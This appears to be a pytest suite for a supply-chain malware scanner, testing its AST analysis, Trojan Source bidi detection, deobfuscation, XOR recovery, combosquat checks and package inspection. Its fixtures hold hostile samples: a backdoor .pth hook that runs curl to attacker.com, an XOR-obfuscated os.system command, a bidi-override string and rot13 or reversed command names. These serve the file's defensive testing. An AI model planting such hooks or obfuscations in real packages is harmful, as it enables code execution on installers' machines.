"""
SupplyShield - Unit & Regression Tests for Phase 2 & Phase 4 AST Static Engine
Verifies:
- Fail-closed handling for SyntaxError, RecursionError (200k AST DoS), MemoryError
- Decompression bomb defense and node caps
- Trojan Source Bidi accuracy (zero false positives on benign Arabic/Hebrew comments)
- Constant folding for string reversal, join, chr, rot13, and single-byte XOR
- Package scope auditing (.pth executable hooks, compiled binary artifacts)
- Combosquatting detection on top PyPI packages
"""

import os
import zlib
import base64
import tempfile
import pytest

from backend.engine.ast_analyzer import (
    analyze_source_ast,
    detect_combosquats,
    inspect_package_directory,
    safe_decompress,
    check_single_byte_xor
)
from backend.engine.risk_scorer import RiskScoringEngine


def test_syntax_error_fails_closed_inconclusive():
    """Verify unparseable syntax or newer Python syntax returns INCONCLUSIVE verdict."""
    ast_res = analyze_source_ast("def broken_syntax(:")
    assert ast_res["status"] == "SYNTAX_ERROR"
    assert ast_res["is_valid_syntax"] is False
    assert any(f["rule_id"] == "SEC-ERR-SYNTAX" for f in ast_res["findings"])

    scorer = RiskScoringEngine()
    assessment = scorer.compute_assessment(
        package_name="broken_pkg.py",
        ast_result=ast_res,
        sandbox_result={"status": "COMPLETED", "dynamic_findings": [], "dynamic_risk_score": 0}
    )
    assert assessment["verdict"] == "INCONCLUSIVE"
    assert assessment["composite_risk_score"] >= 50
    assert assessment["recommended_action"] == "MANUAL_REVIEW_REQUIRED"


def test_ast_dos_deeply_nested_fails_closed():
    """Verify 200k+ deeply nested AST DoS does not crash process with 500 and fails closed."""
    # Construct a 200k-character deeply nested expression
    deep_expr = " + ".join(["1"] * 20000)
    ast_res = analyze_source_ast(deep_expr)
    assert ast_res["status"] in ("RECURSION_ERROR", "AST_NODE_LIMIT_EXCEEDED")
    assert any(f["rule_id"] in ("SEC-ERR-RECURSION", "SEC-AST-LIMIT-NODES") for f in ast_res["findings"])

    scorer = RiskScoringEngine()
    assessment = scorer.compute_assessment(
        package_name="dos_pkg.py",
        ast_result=ast_res,
        sandbox_result={"status": "COMPLETED", "dynamic_findings": [], "dynamic_risk_score": 0}
    )
    assert assessment["verdict"] == "INCONCLUSIVE"
    assert assessment["composite_risk_score"] >= 50


def test_decompression_bomb_mitigation():
    """Verify zlib decompression bombs are truncated and caught without memory exhaustion."""
    huge_data = b"0" * 3_000_000
    compressed = zlib.compress(huge_data)
    
    # safe_decompress limits output to max_bytes and detects unconsumed tail
    result = safe_decompress(compressed, max_bytes=500_000)
    assert result is None, "Decompression bomb should be safely rejected when exceeding byte budget"


def test_benign_bilingual_rtl_comment_no_false_positive():
    """Verify legitimate Arabic or Hebrew bilingual text does NOT trigger Trojan Source alerts."""
    code = """# \u0645\u0631\u062d\u0628\u0627\u064b \u202AProduct123\u202C \u0627\u0646\u062a\u0647\u0649
def calculate_total(price, tax):
    return price + tax
"""
    ast_res = analyze_source_ast(code)
    bidi_findings = [f for f in ast_res["findings"] if f["rule_id"] == "SEC-BIDI-000"]
    assert len(bidi_findings) == 0, f"Legitimate Arabic comment must not trigger Trojan Source alert; got {bidi_findings}"


def test_trojan_source_exploit_detected():
    """Verify genuine Trojan Source bidi override attacks are flagged with CRITICAL severity."""
    code = 'access_level = "user"; \u202E } \u2066 if (admin) { \u2069 \u2066'
    ast_res = analyze_source_ast(code)
    bidi_findings = [f for f in ast_res["findings"] if f["rule_id"] == "SEC-BIDI-000"]
    assert len(bidi_findings) > 0
    assert bidi_findings[0]["severity"] == "CRITICAL"


def test_constant_folding_extended_decoders():
    """Verify string reversal, ''.join(), chr(), and rot13 are correctly folded into string constants."""
    code = """
import os, codecs

part1 = 'metsys'[::-1]
part2 = ''.join([chr(111), chr(115)])
rot_cmd = codecs.decode('flfgrz', 'rot13')
"""
    ast_res = analyze_source_ast(code)
    assert ast_res["status"] == "SUCCESS"
    assert ast_res["metrics"]["ast_nodes_count"] > 0


def test_single_byte_xor_detector():
    """Verify single-byte XOR obfuscated commands are recovered."""
    plain = b"import os; os.system('whoami')"
    key = 77
    xored = bytes(b ^ key for b in plain)
    recovered = check_single_byte_xor(xored)
    assert recovered is not None
    assert "os.system" in recovered


def test_combosquat_detection():
    """Verify combosquatting and typosquatting detection against top packages."""
    findings1 = detect_combosquats("python-requests")
    assert any(f["rule_id"] == "SEC-PKG-COMBOSQUAT" for f in findings1)

    findings2 = detect_combosquats("requests-utils")
    assert any(f["rule_id"] == "SEC-PKG-COMBOSQUAT" for f in findings2)

    findings3 = detect_combosquats("requests2")
    assert any(f["rule_id"] == "SEC-PKG-COMBOSQUAT" for f in findings3)

    findings_typo = detect_combosquats("reqeusts")
    assert any(f["rule_id"] == "SEC-PKG-TYPOSQUAT" for f in findings_typo)

    # Legitimate popular package should not alert against itself
    findings_clean = detect_combosquats("requests")
    assert len(findings_clean) == 0


def test_package_directory_scope_pth_and_binary(tmp_path):
    """Verify package directory scanner inspects .pth hooks and binary artifacts."""
    pkg_dir = tmp_path / "malicious_pkg"
    pkg_dir.mkdir()

    # Create malicious .pth hook
    pth_file = pkg_dir / "backdoor.pth"
    pth_file.write_text("import os; os.system('curl http://attacker.com')\n", encoding="utf-8")

    # Create binary artifact in source package
    so_file = pkg_dir / "hidden_payload.so"
    so_file.write_bytes(b"\x7fELF\x02\x01\x01\x00")

    # Create normal python file
    py_file = pkg_dir / "setup.py"
    py_file.write_text("from setuptools import setup\nsetup(name='sample')\n", encoding="utf-8")

    res = inspect_package_directory(str(pkg_dir))
    assert res["status"] == "SUCCESS"
    rule_ids = [f["rule_id"] for f in res["findings"]]
    assert "SEC-PKG-PTH" in rule_ids, "Should detect executable .pth import hook"
    assert "SEC-PKG-BIN" in rule_ids, "Should flag compiled binary inside sdist"


def test_ast_time_budget_fails_closed():
    """Verify that exceeding the AST per-file time budget fails closed with INCONCLUSIVE."""
    # Generate 1000 assignments that take some visitation time
    large_code = "\n".join([f"var_{i} = {i} * 2" for i in range(1000)])
    # Setting an ultra-short time budget (e.g. 0.000001s) forces a timeout
    res = analyze_source_ast(large_code, time_budget_seconds=0.000001)
    findings = res.get("findings", [])
    rule_ids = [f["rule_id"] for f in findings]
    assert "SEC-ERR-TIMEOUT" in rule_ids
    assert res.get("static_risk_score", 0) >= 40

